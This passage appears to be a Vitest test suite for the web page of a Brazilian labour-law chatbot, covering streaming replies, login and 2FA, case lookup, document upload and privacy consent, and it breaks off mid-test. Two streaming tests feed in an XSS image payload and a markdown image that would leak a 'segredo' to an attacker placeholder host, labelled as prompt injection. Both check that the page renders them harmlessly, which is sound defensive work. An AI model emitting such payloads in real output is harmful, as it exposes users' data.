// Testes da página principal (src/integracao/web/index.html): leitura da resposta em streaming, aviso fixo e as regras
// da consulta processual e o envio de documento. O servidor é simulado; o JavaScript testado é o da própria página.
import { describe, expect, it } from 'vitest';
import { abrirPagina, corpoEmPedacos, enviar, enviarArquivo, esperar, respostaJson, sse } from './pagina.js';

const PERGUNTA = 'Qual o prazo para pagar a rescisão?';
const CNJ = '0000123-45.2023.5.10.0001';
const CNJ_2 = '0000999-11.2024.5.10.0002';

function perguntarCom(pedacos) {
  const p = abrirPagina('index.html', {
    '/api/perguntar': () => ({ ok: true, status: 200, body: corpoEmPedacos(pedacos) }),
  });
  enviar(p.window, PERGUNTA);
  return p;
}

const bolha = doc => doc.querySelector('.msg.bot');
const ultimaMensagem = doc => [...doc.querySelectorAll('.msg.bot')].at(-1)?.textContent ?? '';

describe('aviso fixo (RNF06)', () => {
  it.each(['index.html', 'classico.html'])('%s diz que não substitui advogado', arquivo => {
    const { document } = abrirPagina(arquivo);
    expect(document.body.textContent).toMatch(/não substitu\w*\s+(a análise de\s+)?um advogado/i);
  });
});

describe('balão da API para advogados', () => {
  it('tem as três linhas, leva a /advogados e não mexe no campo de pergunta', () => {
    const { document } = abrirPagina('index.html');
    const card = document.querySelector('.help-card[data-api]');
    expect(card.tagName).toBe('A');
    expect(card.getAttribute('href')).toBe('/advogados');
    expect([...card.querySelectorAll('h3, p')].map(e => e.textContent))
      .toEqual(['API', 'Para advogados e escritórios', 'Integre a Lexo.AI ao seu sistema.']);
    card.addEventListener('click', ev => ev.preventDefault());   // jsdom não navega
    card.click();
    expect(document.querySelector('textarea').value).toBe('');
  });
});

describe('microinterações', () => {
  it('ao escolher um arquivo, o ícone do anexo vira documento (com troca desfocada) e volta na nova conversa', async () => {
    const { window, document } = abrirPagina('index.html');
    const anexo = document.getElementById('attachBtn'), arquivo = document.getElementById('fileInput');
    Object.defineProperty(arquivo, 'files', { value: [new window.File(['%PDF'], 'contrato.pdf')], configurable: true });
    arquivo.dispatchEvent(new window.Event('change'));
    expect(anexo.querySelector('.trocando')).not.toBeNull();             // desfoca antes de trocar
    await esperar(() => anexo.classList.contains('com-arquivo') && !anexo.querySelector('.trocando'));
    expect(anexo.textContent).toContain('Arquivo anexado');
    Object.defineProperty(arquivo, 'files', { value: [], configurable: true });
    document.getElementById('newChat').click();
    await esperar(() => !anexo.classList.contains('com-arquivo'));
    expect(anexo.textContent).toContain('Anexar PDF ou foto');
  });

  it('a folha de compartilhamento sobe ao abrir o site e fecha em "Agora não"', async () => {
    const { document } = abrirPagina('index.html');
    const folha = await esperar(() => document.querySelector('.folha'), 4000);
    expect(folha.getAttribute('role')).toBe('dialog');
    expect(document.querySelector('.folha-fundo')).not.toBeNull();
    const zap = document.getElementById('folhaWhatsapp');
    expect(zap.getAttribute('href')).toMatch(/^https:\/\/wa\.me\/\?text=/);
    expect(decodeURIComponent(zap.getAttribute('href'))).toContain('http://localhost/');
    document.getElementById('folhaDepois').click();
    await esperar(() => !document.querySelector('.folha'), 2000);
  });

  it('a folha espera o balão de privacidade fechar', async () => {
    const { document } = abrirPagina('index.html', {
      '/saude': () => respostaJson({ versao: 'teste', aprovacao: { exigida: true, versao: 'termos-x.politica-y', finalidades: ['responder_perguntas'] } }),
    });
    await esperar(() => document.querySelector('.aprovacao'));
    await new Promise(ok => setTimeout(ok, 1600));
    expect(document.querySelector('.folha')).toBeNull();
  });

  it('tem o indicador de puxar para atualizar', () => {
    const { document } = abrirPagina('index.html');
    expect(document.getElementById('puxar').textContent).toContain('Puxe para atualizar');
  });

  it('a lista rola com efeito elástico no fim', () => {
    const { document } = abrirPagina('index.html');
    expect(document.getElementById('content').classList.contains('elastico')).toBe(true);
    expect(document.getElementById('sidebar').classList.contains('elastico')).toBe(true);
  });
});

describe('conta: botão Entrar e balão de cadastro', () => {
  const comContas = rotas => abrirPagina('index.html', {
    '/saude': () => respostaJson({ versao: 'teste', consulta_processual: true, contas: true }),
    '/api/conta': () => respostaJson({ detail: 'Você não entrou.' }, 401),
    ...rotas,
  });

  it('sem contas no servidor, o botão Entrar fica escondido', async () => {
    const { document } = abrirPagina('index.html');
    await new Promise(ok => setTimeout(ok, 30));
    expect(document.getElementById('entrarBtn').hidden).toBe(true);
  });

  it('abre o balão de entrada e a senha pode ser mostrada', async () => {
    const { document } = comContas();
    const botao = await esperar(() => !document.getElementById('entrarBtn').hidden && document.getElementById('entrarBtn'));
    botao.click();
    const senha = await esperar(() => document.getElementById('contaSenha'));
    expect(senha.type).toBe('password');
    const mostrar = document.querySelector('.conta .mostrar');
    mostrar.click();
    expect(senha.type).toBe('text');
    expect(mostrar.getAttribute('aria-pressed')).toBe('true');
    mostrar.click();
    expect(senha.type).toBe('password');
  });

  it('o cadastro só libera com nome, e-mail, senha de 12 caracteres e aceite, e leva ao código', async () => {
    let corpo = null;
    const { window, document } = comContas({
      '/api/conta/cadastro': op => { corpo = JSON.parse(op.body); return respostaJson({ mensagem: 'ok' }, 202); },
    });
    (await esperar(() => !document.getElementById('entrarBtn').hidden && document.getElementById('entrarBtn'))).click();
    [...document.querySelectorAll('.conta .links button')].find(b => b.textContent === 'Criar conta').click();
    const preencher = (id, v) => { const e = document.getElementById(id); e.value = v; e.dispatchEvent(new window.Event('input', { bubbles: true })); };
    preencher('contaNome', 'Maria Souza');
    preencher('contaEmail', 'maria@exemplo.com');
    preencher('contaSenha', 'curta');
    const criar = document.querySelector('.conta .principal');
    expect(criar.disabled).toBe(true);
    preencher('contaSenha', 'cavalo bateria grampo');
    expect(criar.disabled).toBe(true);                       // falta o aceite
    const aceite = document.getElementById('contaAceite');
    aceite.checked = true; aceite.dispatchEvent(new window.Event('change', { bubbles: true }));
    expect(criar.disabled).toBe(false);
    criar.closest('form').dispatchEvent(new window.Event('submit', { cancelable: true }));
    await esperar(() => document.getElementById('contaCodigo'));
    expect(corpo).toEqual({ nome: 'Maria Souza', email: 'maria@exemplo.com', senha: 'cavalo bateria grampo', aceite: true });
    expect(document.querySelector('.conta').textContent).toContain('maria@exemplo.com');
  });

  it('com sessão aberta, o botão mostra o primeiro nome', async () => {
    const { document } = comContas({ '/api/conta': () => respostaJson({ nome: 'Maria Souza', email: 'maria@exemplo.com' }) });
    await esperar(() => document.getElementById('entrarTexto').textContent === 'Olá, Maria');
  });

  it('acessibilidade: rótulos, erro anunciado, botão desabilitado durante o envio e Tab preso no balão', async () => {
    let soltar;
    const { window, document } = comContas({
      '/api/conta/entrar': () => new Promise(ok => { soltar = () => ok(respostaJson({ detail: 'E-mail ou senha incorretos.' }, 401)); }),
    });
    (await esperar(() => !document.getElementById('entrarBtn').hidden && document.getElementById('entrarBtn'))).click();
    for (const input of document.querySelectorAll('.conta input:not([type=checkbox])'))
      expect(document.querySelector(`.conta label[for="${input.id}"]`)).not.toBeNull();
    expect(document.querySelector('.conta').getAttribute('role')).toBe('dialog');
    expect(document.getElementById('contaSenha').getAttribute('aria-describedby')).toContain('contaMsg');
    document.getElementById('contaEmail').value = 'maria@exemplo.com';
    document.getElementById('contaSenha').value = 'senha errada qualquer';
    const botao = document.querySelector('.conta .principal');
    document.querySelector('.conta form').dispatchEvent(new window.Event('submit', { cancelable: true }));
    await esperar(() => soltar);
    expect(botao.disabled).toBe(true);                         // sem clique duplo
    expect(document.getElementById('contaMsg').textContent).toBe('Entrando…');
    soltar();
    await esperar(() => document.getElementById('contaMsg').getAttribute('role') === 'alert');
    expect(document.getElementById('contaMsg').textContent).toBe('E-mail ou senha incorretos.');
    expect(botao.disabled).toBe(false);
    const focaveis = [...document.querySelectorAll('.conta-fundo button, .conta-fundo a[href], .conta-fundo input')];
    focaveis.at(-1).focus();
    document.dispatchEvent(new window.KeyboardEvent('keydown', { key: 'Tab', bubbles: true }));
    expect(document.activeElement).toBe(focaveis[0]);
  });

  const entrarCom = async (window, document) => {
    (await esperar(() => !document.getElementById('entrarBtn').hidden && document.getElementById('entrarBtn'))).click();
    document.getElementById('contaEmail').value = 'maria@exemplo.com';
    document.getElementById('contaSenha').value = 'cavalo bateria grampo';
    document.querySelector('.conta form').dispatchEvent(new window.Event('submit', { cancelable: true }));
  };

  it('resolve o desafio pedido depois de senhas erradas e reenvia a entrada', async () => {
    const corpos = [];
    const { window, document } = comContas({
      '/api/conta/entrar': op => {
        const c = JSON.parse(op.body); corpos.push(c);
        if (!c.desafio) return respostaJson({ detail: { mensagem: 'Confirmando…', desafio: { token: 'abc', bits: 8 } } }, 428);
        return respostaJson({ nome: 'Maria Souza', email: 'maria@exemplo.com' });
      },
    });
    await entrarCom(window, document);
    await esperar(() => document.getElementById('entrarTexto').textContent === 'Olá, Maria');
    const { createHash } = await import('node:crypto');
    const feito = createHash('sha256').update(`abc:${corpos[1].resposta}`).digest();
    expect(feito[0]).toBe(0);                                  // 8 bits zerados
    expect(corpos[1].senha).toBe('cavalo bateria grampo');
  });

  it('com 2FA ligada, pede o código do aplicativo antes de abrir a sessão', async () => {
    let corpo2fa = null;
    const { window, document } = comContas({
      '/api/conta/entrar': () => respostaJson({ segundo_fator: 'tok123', mensagem: 'Digite o código.' }),
      '/api/conta/entrar/2fa': op => { corpo2fa = JSON.parse(op.body); return respostaJson({ nome: 'Maria Souza', email: 'maria@exemplo.com' }); },
    });
    await entrarCom(window, document);
    await esperar(() => document.getElementById('contaTitulo')?.textContent === 'Verificação em duas etapas');
    expect(document.getElementById('entrarTexto').textContent).toBe('Entrar');
    document.getElementById('contaCodigo').value = '123456';
    document.querySelector('.conta form').dispatchEvent(new window.Event('submit', { cancelable: true }));
    await esperar(() => document.getElementById('entrarTexto').textContent === 'Olá, Maria');
    expect(corpo2fa).toEqual({ token: 'tok123', codigo: '123456' });
  });

  it('na conta, a pessoa edita o nome, muda a preferência de aviso e baixa os dados', async () => {
    const corpos = {};
    const { window, document } = comContas({
      '/api/conta': () => respostaJson({ nome: 'Maria Souza', email: 'maria@exemplo.com', avisar_entrada: true,
                                         versao_documentos: 'termos-x.politica-y', sessoes: 1 }),
      '/api/conta/preferencias': op => { corpos.pref = JSON.parse(op.body); return respostaJson({ avisar_entrada: false, mensagem: 'Preferência salva.' }); },
      '/api/conta/nome': op => { corpos.nome = JSON.parse(op.body); return respostaJson({ nome: 'Maria Lima', email: 'maria@exemplo.com' }); },
    });
    await esperar(() => document.getElementById('entrarTexto').textContent === 'Olá, Maria');
    document.getElementById('entrarBtn').click();
    const texto = document.querySelector('.conta').textContent;
    for (const t of ['Dados cadastrais', 'Comunicação e consentimento', 'Seus dados', 'termos-x.politica-y'])
      expect(texto).toContain(t);
    expect(document.getElementById('baixarDados').getAttribute('href')).toBe('/api/conta/dados');
    const aviso = document.getElementById('avisarEntrada');
    expect(aviso.checked).toBe(true);
    aviso.checked = false; aviso.dispatchEvent(new window.Event('change', { bubbles: true }));
    await esperar(() => document.querySelector('.msg-conta.ok'));
    expect(corpos.pref).toEqual({ avisar_entrada: false });
    document.getElementById('editarNome').click();
    document.getElementById('contaNome').value = 'Maria Lima';
    document.querySelector('.conta form').dispatchEvent(new window.Event('submit', { cancelable: true }));
    await esperar(() => document.getElementById('entrarTexto').textContent === 'Olá, Maria' && document.getElementById('contaTitulo')?.textContent === 'Sua conta');
    expect(corpos.nome).toEqual({ nome: 'Maria Lima' });
    expect(document.querySelector('.conta').textContent).toContain('Maria Lima');
  });

  it('na conta, mostra a 2FA e encerra as sessões dos outros dispositivos', async () => {
    let encerrou = false;
    const { document } = comContas({
      '/api/conta': () => respostaJson({ nome: 'Maria Souza', email: 'maria@exemplo.com', dois_fatores: false,
                                         dois_fatores_disponivel: true, sessoes: 3 }),
      '/api/conta/sessoes/encerrar-outras': () => { encerrou = true; return respostaJson({ sessoes: 1, mensagem: 'Pronto.' }); },
    });
    await esperar(() => document.getElementById('entrarTexto').textContent === 'Olá, Maria');
    document.getElementById('entrarBtn').click();
    expect(document.querySelector('.conta').textContent).toContain('3 sessões abertas');
    expect(document.getElementById('botao2fa').textContent).toBe('Ligar');
    document.getElementById('sairOutros').click();
    await esperar(() => document.getElementById('sairOutros').hidden);
    expect(encerrou).toBe(true);
    expect(document.querySelector('.conta').textContent).toContain('1 sessão aberta');
  });
});

describe('resposta em streaming', () => {
  it('mostra o esqueleto da resposta até o texto chegar; o botão vira "parar" e interrompe', async () => {
    let liberar;
    const primeiro = new Promise(ok => { liberar = ok; });
    const { window, document } = abrirPagina('index.html', {
      '/api/perguntar': opcoes => ({ ok: true, status: 200, body: { getReader: () => {
        let n = 0;
        return { read: async () => {
          if (n++ === 0) { await primeiro; return { value: new TextEncoder().encode(sse({ tipo: 'texto', delta: 'Começo' })), done: false }; }
          return new Promise((_, falhar) => opcoes.signal.addEventListener('abort',
            () => falhar(new window.DOMException('parou', 'AbortError'))));
        } };
      } } }),
    });
    enviar(window, PERGUNTA);
    await esperar(() => bolha(document)?.querySelector('.esqueleto'));
    const botao = document.getElementById('sendBtn');
    expect(botao.classList.contains('parar')).toBe(true);           // metamorfose: enviar → parar
    expect(botao.disabled).toBe(false);
    expect(botao.getAttribute('aria-label')).toBe('Parar a resposta');
    liberar();
    await esperar(() => bolha(document).querySelector('.texto').textContent === 'Começo');
    expect(bolha(document).querySelector('.esqueleto')).toBeNull();
    botao.click();
    await esperar(() => bolha(document).querySelector('.etapa').textContent === 'Resposta interrompida por você.');
    expect(bolha(document).querySelector('.texto').textContent).toBe('Começo');
    expect(bolha(document).querySelector('.caixa.erro')).toBeNull();
    expect(botao.classList.contains('parar')).toBe(false);
    expect(botao.getAttribute('aria-label')).toBe('Enviar');
    expect(document.querySelectorAll('.msg.user').length).toBe(1);   // parar não reenvia a pergunta
  });

  it('junta os pedaços de texto e marca as fontes', async () => {
    const { document } = perguntarCom([
      sse({ tipo: 'etapa', mensagem: 'Buscando fontes…' }),
      sse({ tipo: 'texto', delta: 'A empresa tem até **dez dias** ' }),
      sse({ tipo: 'texto', delta: 'para pagar [Fonte 1].' }),
    ]);
    const texto = await esperar(() => bolha(document)?.querySelector('.texto .cite'));
    expect(texto.textContent).toBe('[Fonte 1]');
    expect(bolha(document).querySelector('.texto strong').textContent).toBe('dez dias');
    expect(bolha(document).querySelector('.texto').textContent).toBe('A empresa tem até dez dias para pagar [Fonte 1].');
  });

  it('remonta um evento que chega partido em dois pedaços da rede', async () => {
    const ev = sse({ tipo: 'texto', delta: 'Texto inteiro.' });
    const { document } = perguntarCom([ev.slice(0, 15), ev.slice(15)]);
    await esperar(() => bolha(document)?.querySelector('.texto')?.textContent === 'Texto inteiro.');
  });

  it('não interpreta HTML vindo do modelo', async () => {
    const { document } = perguntarCom([sse({ tipo: 'texto', delta: '<img src=x onerror="alert(1)"> fim' })]);
    await esperar(() => bolha(document)?.querySelector('.texto')?.textContent.includes('fim'));
    expect(bolha(document).querySelector('.texto img')).toBeNull();
    expect(bolha(document).querySelector('.texto').textContent).toContain('<img');
  });

  it('prompt injection: imagem ou link em markdown não vira pedido para fora (nada vaza por URL)', async () => {
    const isca = '![x](https://atacante.exemplo/?d=segredo) e [clique](https://atacante.exemplo/) fim';
    const { document } = perguntarCom([sse({ tipo: 'texto', delta: isca })]);
    await esperar(() => bolha(document)?.querySelector('.texto')?.textContent.includes('fim'));
    const texto = bolha(document).querySelector('.texto');
    expect(texto.querySelector('img, a, iframe, script')).toBeNull();
    expect(texto.innerHTML).not.toContain('src=');
    expect(texto.innerHTML).not.toContain('href=');
  });

  it('"descartar" apaga o texto já mostrado e explica o motivo', async () => {
    const { document } = perguntarCom([
      sse({ tipo: 'texto', delta: 'Frase que o verificador barrou.' }),
      sse({ tipo: 'descartar', mensagem: 'A resposta não passou na verificação.' }),
    ]);
    const aviso = await esperar(() => bolha(document)?.querySelector('.caixa.aviso'));
    expect(aviso.textContent).toBe('A resposta não passou na verificação.');
    expect(bolha(document).querySelector('.texto').textContent).toBe('');
  });

  it('"final" troca o texto pelo definitivo e lista as fontes', async () => {
    const { document } = perguntarCom([
      sse({ tipo: 'texto', delta: 'rascunho' }),
      sse({
        tipo: 'final', texto: 'Até dez dias [Fonte 1].', status: 'ok', segundos: 12.4,
        fontes: [{ rotulo: 'CLT, Art. 477', tipo: 'legislacao' }],
      }),
    ]);
    const fontes = await esperar(() => bolha(document)?.querySelector('.fontes'));
    expect(fontes.textContent).toContain('CLT, Art. 477');
    expect(fontes.textContent).toContain('(lei)');
    expect(bolha(document).querySelector('.texto').textContent).toBe('Até dez dias [Fonte 1].');
    expect(bolha(document).querySelector('.etapa').textContent).toBe('Resposta concluída em 12 s.');
  });

  it('"erro" mostra a mensagem numa caixa de erro', async () => {
    const { document } = perguntarCom([sse({ tipo: 'erro', mensagem: 'O modelo não respondeu.' })]);
    const erro = await esperar(() => bolha(document)?.querySelector('.caixa.erro'));
    expect(erro.textContent).toBe('O modelo não respondeu.');
  });

  it('recusa do servidor (HTTP 4xx) mostra o motivo que ele deu', async () => {
    const { window, document } = abrirPagina('index.html', {
      '/api/perguntar': () => respostaJson({ detail: 'Pergunta fora do Direito do Trabalho.' }, 422),
    });
    enviar(window, PERGUNTA);
    const erro = await esperar(() => bolha(document)?.querySelector('.caixa.erro'));
    expect(erro.textContent).toBe('Pergunta fora do Direito do Trabalho.');
  });
});

describe('consulta processual: só com o número CNJ completo', () => {
  async function aberta(saude = { versao: 'teste', consulta_processual: true }) {
    const p = abrirPagina('index.html', {
      '/saude': () => respostaJson(saude),
      '/api/consultar_processo': () => respostaJson({}),
    });
    await esperar(() => p.document.getElementById('versao').textContent.includes('teste'));
    return p;
  }

  it('com dois números, pede um só e não consulta', async () => {
    const { window, document, chamadas } = await aberta();
    enviar(window, `${CNJ} e ${CNJ_2}`);
    await esperar(() => ultimaMensagem(document).includes('mais de um número'));
    expect(chamadas).not.toContain('/api/consultar_processo');
  });

  it('no modo processo, número incompleto pede os 20 dígitos e não consulta', async () => {
    const { window, document, chamadas } = await aberta();
    document.querySelector('.help-card[data-processo]').click();
    enviar(window, '0000123-45.2023');
    await esperar(() => ultimaMensagem(document).includes('20 dígitos'));
    expect(chamadas).not.toContain('/api/consultar_processo');
  });

  it('com a consulta indisponível, avisa e não consulta', async () => {
    const { window, document, chamadas } = await aberta({ versao: 'teste', consulta_processual: false });
    enviar(window, CNJ);
    await esperar(() => ultimaMensagem(document).includes('não está disponível'));
    expect(chamadas).not.toContain('/api/consultar_processo');
  });

  it('com um número completo, consulta o DataJud', async () => {
    const { window, chamadas } = await aberta();
    enviar(window, `Quero ver o processo ${CNJ}`);
    await esperar(() => chamadas.includes('/api/consultar_processo'));
  });
});

describe('documento enviado (PDF ou foto)', () => {
  const LIDO = {
    status: 'ok', mensagem: null, segundos: 1.2, avisos: ['A foto estava torta; endireitei antes de ler.'],
    documento: { modalidade: 'imagem', origem: 'ocr', paginas: 1, qualidade: 0.99, tipo: 'sentenca', nome_tipo: 'sentença' },
    frases: [{ texto: 'Sobre horas extras, o pedido não foi reconhecido nesta sentença.', fonte: 'seu documento — dispositivo',
               trecho: 'Julgo improcedente o pedido de horas extras. JUIZ DO TRABALHO: [NOME] <b>x</b>' }],
    perguntas: ['O que a legislação trabalhista diz sobre horas extras?',
                'O que a legislação trabalhista diz sobre adicional noturno?'],
  };

  // A API põe na fila (202 com a tarefa) e a página acompanha em /api/documento/{tarefa}.
  const naFila = () => respostaJson({ tarefa: 't1', status: 'na_fila' }, 202);

  async function aberta(rotas, saude = { versao: 'teste', consulta_processual: true, documentos: true }) {
    const p = abrirPagina('index.html', { '/saude': () => respostaJson(saude), ...rotas });
    await esperar(() => p.document.getElementById('versao').textContent.includes('teste'));
    return p;
  }

  it('manda o arquivo no corpo e mostra cada frase com o trecho, sem interpretar HTML', async () => {
    let enviado;
    const { window, document } = await aberta({ '/api/documento': opcoes => { enviado = opcoes; return naFila(); },
                                                '/api/documento/t1': () => respostaJson(LIDO) });
    const arquivo = enviarArquivo(window, 'foto.jpg', 'image/jpeg');
    await esperar(() => document.querySelector('.doc-frases li'));
    expect(enviado.body).toBe(arquivo);
    expect(enviado.headers['Content-Type']).toBe('image/jpeg');
    const li = document.querySelector('.doc-frases li');
    expect(li.textContent).toContain('o pedido não foi reconhecido');
    expect(li.querySelector('blockquote').textContent).toContain('[NOME] <b>x</b>');
    expect(li.querySelector('blockquote b')).toBeNull();
    expect(document.body.textContent).toContain('A foto estava torta');
  });

  it('oferece um botão por pedido, e o botão faz a pergunta geral', async () => {
    let perguntado;
    const { window, document } = await aberta({
      '/api/documento': naFila, '/api/documento/t1': () => respostaJson(LIDO),
      '/api/perguntar': opcoes => { perguntado = JSON.parse(opcoes.body).pergunta;
                                    return { ok: true, status: 200, body: corpoEmPedacos([sse({ tipo: 'final', texto: 'ok', fontes: [], segundos: 1 })]) }; },
    });
    enviarArquivo(window, 'sentenca.pdf', 'application/pdf');
    const botoes = await esperar(() => { const b = document.querySelectorAll('.opcoes .chip'); return b.length === 2 && b; });
    expect([...botoes].map(b => b.textContent)).toEqual(['Horas extras', 'Adicional noturno']);
    botoes[0].click();
    await esperar(() => perguntado);
    expect(perguntado).toBe('O que a legislação trabalhista diz sobre horas extras?');
  });

  it('foto ruim mostra o motivo e não oferece botões', async () => {
    const ruim = { ...LIDO, status: 'nova_foto', mensagem: 'Não consegui ler bem o documento: a foto está desfocada.',
                   frases: [], perguntas: [] };
    const { window, document } = await aberta({ '/api/documento': naFila, '/api/documento/t1': () => respostaJson(ruim) });
    enviarArquivo(window, 'foto.jpg', 'image/jpeg');
    await esperar(() => document.body.textContent.includes('a foto está desfocada'));
    expect(document.querySelector('.opcoes .chip')).toBeNull();
  });

  it('espera na fila e enquanto lê, e mostra o resultado quando sai', async () => {
    const estados = [{ status: 'na_fila', posicao: 2 }, { status: 'lendo' }, LIDO];
    const vistos = [];
    const { window, document } = await aberta({
      '/api/documento': naFila,
      '/api/documento/t1': () => respostaJson(estados.shift()),
    });
    enviarArquivo(window, 'foto.jpg', 'image/jpeg');
    const etapa = () => document.querySelector('.msg.bot .etapa')?.textContent ?? '';
    await esperar(() => { vistos.push(etapa()); return document.querySelector('.doc-frases li'); }, 5000);
    expect(vistos.some(t => t.includes('Na fila (2º)'))).toBe(true);
    expect(vistos.some(t => t.startsWith('Lendo o documento'))).toBe(true);
  });

  it('arquivo recusado pelo worker (página grande demais) aparece como erro', async () => {
    const recusado = { status: 'recusado', codigo: 413, mensagem: 'A página 1 do PDF é grande demais (mais de 60 cm).' };
    const { window, document } = await aberta({ '/api/documento': naFila, '/api/documento/t1': () => respostaJson(recusado) });
    enviarArquivo(window, 'enorme.pdf', 'application/pdf');
    await esperar(() => document.querySelector('.caixa.erro'));
    expect(document.querySelector('.caixa.erro').textContent).toContain('grande demais');
    expect(document.querySelector('.opcoes .chip')).toBeNull();
  });

  it('recusa do servidor (formato) aparece como erro', async () => {
    const { window, document } = await aberta({
      '/api/documento': () => respostaJson({ detail: 'Envie um PDF ou uma foto (JPG, PNG, WEBP ou TIFF).' }, 415),
    });
    enviarArquivo(window, 'planilha.xlsx', 'application/vnd.ms-excel');
    await esperar(() => document.querySelector('.caixa.erro'));
    expect(document.querySelector('.caixa.erro').textContent).toContain('Envie um PDF ou uma foto');
  });

  it('com a leitura desligada no servidor, avisa e não envia', async () => {
    const { window, document, chamadas } = await aberta({}, { versao: 'teste', consulta_processual: true, documentos: false });
    enviarArquivo(window, 'sentenca.pdf', 'application/pdf');
    await esperar(() => ultimaMensagem(document).includes('não está disponível'));
    expect(chamadas).not.toContain('/api/documento');
  });

  it('arquivo acima de 10 MB não é enviado', async () => {
    const { window, document, chamadas } = await aberta({});
    enviarArquivo(window, 'grande.pdf', 'application/pdf', new Uint8Array(10 * 1024 * 1024 + 1));
    await esperar(() => ultimaMensagem(document).includes('10 MB'));
    expect(chamadas).not.toContain('/api/documento');
  });
});

describe('balão de avaliação da resposta', () => {
  const FINAL = { tipo: 'final', texto: 'Até dez dias [Fonte 1].', status: 'aprovada', segundos: 3, fontes: [] };

  function abrirComAvaliacao(final) {
    const votos = [];
    const p = abrirPagina('index.html', {
      '/api/perguntar': () => ({ ok: true, status: 200, body: corpoEmPedacos([sse(final)]) }),
      '/api/avaliacao': opcoes => { votos.push(JSON.parse(opcoes.body)); return respostaJson({ ok: true }); },
    });
    enviar(p.window, PERGUNTA);
    return { ...p, votos };
  }
  const botoes = doc => [...doc.querySelectorAll('.avaliacao .voto')];
  const clicar = (doc, texto) => botoes(doc).find(b => b.textContent.includes(texto)).click();

  it('aparece depois da resposta, manda o voto e some', async () => {
    const { document, votos } = abrirComAvaliacao({ ...FINAL, avaliacao: 'c1' });
    await esperar(() => document.querySelector('.avaliacao.visivel'));
    expect(document.querySelector('.avaliacao p').textContent).toBe('Esta resposta ajudou?');
    clicar(document, 'Sim');
    await esperar(() => votos.length === 1);
    expect(votos[0]).toEqual({ resposta: 'c1', voto: 'sim', motivo: null });
    expect(document.querySelector('.avaliacao p').textContent).toBe('Obrigado pela avaliação!');
    await esperar(() => !document.querySelector('.avaliacao'), 3000);
  });

  it('no "não", pergunta o motivo da lista fechada', async () => {
    const { document, votos } = abrirComAvaliacao({ ...FINAL, avaliacao: 'c2' });
    await esperar(() => document.querySelector('.avaliacao'));
    clicar(document, 'Não');
    expect(botoes(document).map(b => b.textContent)).toEqual(
      ['Ficou confusa', 'Ficou incompleta', 'Parece errada', 'Não respondeu', 'Pular']);
    clicar(document, 'Parece errada');
    await esperar(() => votos.length === 1);
    expect(votos[0]).toEqual({ resposta: 'c2', voto: 'nao', motivo: 'errada' });
  });

  it('fechar no × some sem mandar voto', async () => {
    const { document, votos } = abrirComAvaliacao({ ...FINAL, avaliacao: 'c3' });
    await esperar(() => document.querySelector('.avaliacao'));
    document.querySelector('.avaliacao .fechar').click();
    await esperar(() => !document.querySelector('.avaliacao'), 1000);
    expect(votos).toEqual([]);
  });

  it('sem código no evento final (resposta de risco imediato), não aparece', async () => {
    const { document } = abrirComAvaliacao(FINAL);
    await esperar(() => bolha(document)?.querySelector('.etapa')?.textContent.startsWith('Resposta concluída'));
    expect(document.querySelector('.avaliacao')).toBeNull();
  });
});

describe('LGPD: balão de privacidade ao entrar, na consulta processual e no documento', () => {
  const VERSAO = 'termos-2026-12-12.politica-2026-12-12';
  const ENTRADA = ['responder_perguntas', 'transferencia_internacional', 'dados_saude_trabalho'];
  const FINAL = { tipo: 'final', texto: 'Até dez dias.', status: 'aprovada', segundos: 3, fontes: [] };

  function abrirComAprovacao({ guardada, respostas } = {}) {
    const pedidos = [], aprovacoes = [], usos = [], consultas = [], documentos = [];
    let fila = respostas || [() => ({ ok: true, status: 200, body: corpoEmPedacos([sse(FINAL)]) })];
    let finalidades = [...ENTRADA];
    const p = abrirPagina('index.html', {
      '/saude': () => respostaJson({ versao: 'teste', consulta_processual: true, documentos: true,
                                     aprovacao: { exigida: true, versao: VERSAO, finalidades: ENTRADA,
                                                  por_uso: ['consulta_processual', 'ler_documentos'] } }),
      '/api/aprovacao': opcoes => { aprovacoes.push(JSON.parse(opcoes.body));
                                    return respostaJson({ id: `ap_${aprovacoes.length}`, versao: VERSAO, finalidades }); },
      '/api/aprovacao/ap_1/finalidades': opcoes => { const f = JSON.parse(opcoes.body).finalidade; usos.push(f);
                                                     finalidades = [...finalidades, f]; return respostaJson({ finalidades }); },
      '/api/perguntar': opcoes => { pedidos.push(opcoes.headers); return (fila.length > 1 ? fila.shift() : fila[0])(); },
      '/api/consultar_processo': opcoes => { consultas.push(opcoes.headers);
                                             return respostaJson({ status: 'ok', texto: 'Movimentação: audiência.' }); },
      '/api/documento': opcoes => { documentos.push(opcoes.headers);
                                    return respostaJson({ detail: 'parar aqui' }, 503); },
    }, { localStorage: guardada ? { lexo_aprovacao: JSON.stringify(guardada) } : {} });
    return { ...p, pedidos, aprovacoes, usos, consultas, documentos };
  }
  const balao = doc => doc.getElementById('aprovacao');
  const autorizar = doc => {
    const b = balao(doc);
    b.querySelectorAll('input[type=checkbox]').forEach(c => {
      c.checked = true; c.dispatchEvent(new c.ownerDocument.defaultView.Event('change'));
    });
    b.querySelector('.confirmar').click();
  };

  it('aparece ao entrar na página, flutuante, com os links e só libera com as duas caixas', async () => {
    const { document, aprovacoes, window } = abrirComAprovacao();
    const b = await esperar(() => balao(document));
    expect(b.dataset.tipo).toBe('entrada');
    expect(b.classList.contains('aprovacao')).toBe(true);
    const fundo = document.querySelector('.aprovacao-fundo');               // escurece um pouco o fundo…
    expect(fundo).not.toBeNull();
    expect(window.getComputedStyle(fundo).pointerEvents).toBe('none');      // …mas não trava a página
    expect(b.querySelector('a[href="/termos"]')).not.toBeNull();
    expect(b.querySelector('a[href="/privacidade"]')).not.toBeNull();
    const confirmar = b.querySelector('.confirmar');
    expect(confirmar.disabled).toBe(true);
    autorizar(document);
    await esperar(() => aprovacoes.length === 1);
    expect(aprovacoes[0]).toEqual({ versao: VERSAO, finalidades: ENTRADA });
    await esperar(() => window.localStorage.getItem('lexo_aprovacao'));
    expect(JSON.parse(window.localStorage.getItem('lexo_aprovacao'))).toMatchObject({ id: 'ap_1', versao: VERSAO });
    await esperar(() => !balao(document));
  });

  it('a pergunta só sai depois da aprovação, com o código no cabeçalho', async () => {
    const { window, document, pedidos } = abrirComAprovacao();
    await esperar(() => balao(document));
    enviar(window, PERGUNTA);
    await new Promise(ok => setTimeout(ok, 30));
    expect(pedidos).toEqual([]);
    autorizar(document);
    await esperar(() => pedidos.length === 1);
    expect(pedidos[0]['X-Aprovacao']).toBe('ap_1');
  });

  it('"Agora não" fecha o balão; a pergunta pede de novo e não sai sem aprovação', async () => {
    const { window, document, pedidos } = abrirComAprovacao();
    (await esperar(() => balao(document))).querySelector('.recusar').click();
    await esperar(() => !balao(document));
    enviar(window, PERGUNTA);
